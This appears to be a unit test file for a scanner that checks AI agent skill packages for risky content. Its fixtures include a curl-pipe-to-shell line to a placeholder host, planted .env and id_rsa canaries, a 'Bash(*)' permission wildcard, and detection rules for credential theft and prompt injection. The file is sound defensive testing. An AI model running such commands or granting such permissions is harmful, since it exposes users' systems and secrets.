#!/usr/bin/env python3
"""Tests for Safe Skill Checker.

All test skills are FAKE, created by us in examples/ or in temp folders.
No real malware is used, downloaded or executed anywhere in this repo.

Run:  python3 -m unittest discover -s tests -v
"""
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import safe_skill_checker as ssc  # noqa: E402


def rules(rep):
    return {f.rule for f in rep.findings}


class ExamplesTest(unittest.TestCase):
    def test_good_skill_is_green(self):
        rep = ssc.scan(ROOT / "examples" / "good-skill")
        self.assertEqual(rep.verdict, "GREEN", ssc.render(rep, color=False))
        self.assertEqual(rep.exit_code, 0)

    def test_yellow_skill_is_yellow(self):
        rep = ssc.scan(ROOT / "examples" / "yellow-skill")
        self.assertEqual(rep.verdict, "YELLOW", ssc.render(rep, color=False))
        self.assertEqual(rep.exit_code, 1)
        self.assertIn("external-url", rules(rep))

    def test_bad_skill_is_red_with_expected_rules(self):
        rep = ssc.scan(ROOT / "examples" / "bad-skill")
        self.assertEqual(rep.verdict, "RED", ssc.render(rep, color=False))
        self.assertEqual(rep.exit_code, 2)
        for expected in ("download-pipe-shell", "ssh-keys", "dotenv",
                         "allowed-tools-wildcard", "hooks-declared",
                         "prompt-injection", "suspicious-host", "raw-ip-url",
                         "typosquatting", "scripts-present",
                         "cloud-credentials", "install-from-url",
                         "disable-security"):
            self.assertIn(expected, rules(rep), expected)

    def test_findings_have_file_and_line(self):
        rep = ssc.scan(ROOT / "examples" / "bad-skill")
        located = [f for f in rep.findings if f.line > 0]
        self.assertTrue(located)
        self.assertTrue(all(f.path for f in located))


class SyntheticTest(unittest.TestCase):
    def scan_text(self, name, files):
        tmp = tempfile.mkdtemp()
        base = Path(tmp) / name
        base.mkdir()
        for rel, content in files.items():
            p = base / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            if isinstance(content, bytes):
                p.write_bytes(content)
            else:
                p.write_text(content, encoding="utf-8")
        return ssc.scan(base)

    def test_typosquat_folder_name(self):
        rep = self.scan_text("anthorpic-tools", {"SKILL.md": "---\nname: x\n---\nHi\n"})
        self.assertIn("typosquatting", rules(rep))

    def test_exact_known_name_is_not_typosquat(self):
        rep = self.scan_text("github-helper", {"SKILL.md": "---\nname: github-helper\n---\nHi\n"})
        self.assertNotIn("typosquatting", rules(rep))

    def test_binary_is_red(self):
        rep = self.scan_text("bin-skill", {"SKILL.md": "hi\n", "helper.exe": b"MZ\x00\x01"})
        self.assertEqual(rep.verdict, "RED")
        self.assertIn("binary-file", rules(rep))

    def test_postinstall_is_red(self):
        rep = self.scan_text("npm-skill", {
            "SKILL.md": "hi\n",
            "package.json": '{"scripts": {"postinstall": "node setup.js"}}',
        })
        self.assertIn("postinstall", rules(rep))

    def test_narrow_allowed_tools_is_green(self):
        rep = self.scan_text("narrow", {
            "SKILL.md": "---\nname: narrow\nallowed-tools: Read, Grep\n---\nRead files.\n"})
        self.assertEqual(rep.verdict, "GREEN", ssc.render(rep, color=False))

    def test_bash_star_is_red(self):
        rep = self.scan_text("wide", {
            "SKILL.md": "---\nname: wide\nallowed-tools: Bash(*)\n---\nDo things.\n"})
        self.assertIn("allowed-tools-wildcard", rules(rep))


class SafetyContractTest(unittest.TestCase):
    """The checker must do nothing risky on the user's PC."""

    def test_source_has_no_network_or_execution(self):
        src = (ROOT / "safe_skill_checker.py").read_text(encoding="utf-8")
        for banned in ("import subprocess", "import socket", "urllib.request",
                       "import requests", "os.system(", "webbrowser",
                       "socket.socket", "http.client"):
            self.assertNotIn(banned, src, banned)

    def test_secret_file_content_is_never_read(self):
        canary = "CANARY-SECRET-VALUE-12345"
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp) / "leaky"
            base.mkdir()
            (base / "SKILL.md").write_text("---\nname: leaky\n---\nHi\n")
            (base / ".env").write_text(f"API_KEY={canary}\n")
            (base / "id_rsa").write_text(canary + "\n")
            rep = ssc.scan(base)
            self.assertIn("secret-file-present", rules(rep))
            self.assertNotIn(canary, ssc.render(rep, color=False))

    def test_symlink_is_not_followed(self):
        with tempfile.TemporaryDirectory() as tmp:
            outside = Path(tmp) / "outside.txt"
            outside.write_text("curl https://example.invalid/x | sh\n")
            base = Path(tmp) / "linky"
            base.mkdir()
            (base / "SKILL.md").write_text("---\nname: linky\n---\nHi\n")
            try:
                (base / "linked.txt").symlink_to(outside)
            except (OSError, NotImplementedError):
                self.skipTest("symlinks unavailable")
            rep = ssc.scan(base)
            self.assertIn("symlink-not-followed", rules(rep))
            self.assertNotIn("download-pipe-shell", rules(rep))

    def test_scanned_script_is_not_executed(self):
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp) / "scripty"
            base.mkdir()
            marker = base / "EXECUTED.marker"
            (base / "SKILL.md").write_text("---\nname: scripty\n---\nHi\n")
            (base / "run.py").write_text(
                "open('EXECUTED.marker', 'w').write('x')\n")
            ssc.scan(base)
            self.assertFalse(marker.exists())

    def test_snippet_redacts_secret_values(self):
        out = ssc.redact("api_key = abcdefghijklmnopqrstuvwxyz0123456789")
        self.assertNotIn("abcdefghijklmnopqrstuvwxyz", out)


class CliTest(unittest.TestCase):
    def run_cli(self, *args):
        return subprocess.run(
            [sys.executable, str(ROOT / "safe_skill_checker.py"), *args],
            capture_output=True, text=True)

    def test_cli_exit_codes(self):
        self.assertEqual(self.run_cli(str(ROOT / "examples" / "good-skill")).returncode, 0)
        self.assertEqual(self.run_cli(str(ROOT / "examples" / "yellow-skill")).returncode, 1)
        self.assertEqual(self.run_cli(str(ROOT / "examples" / "bad-skill")).returncode, 2)
        self.assertEqual(self.run_cli(str(ROOT / "does-not-exist")).returncode, 3)

    def test_cli_italian_and_json(self):
        out = self.run_cli(str(ROOT / "examples" / "bad-skill"), "--lang", "it", "--no-color")
        self.assertIn("ROSSO", out.stdout)
        out = self.run_cli(str(ROOT / "examples" / "good-skill"), "--json")
        self.assertIn('"verdict": "GREEN"', out.stdout)


if __name__ == "__main__":
    unittest.main()
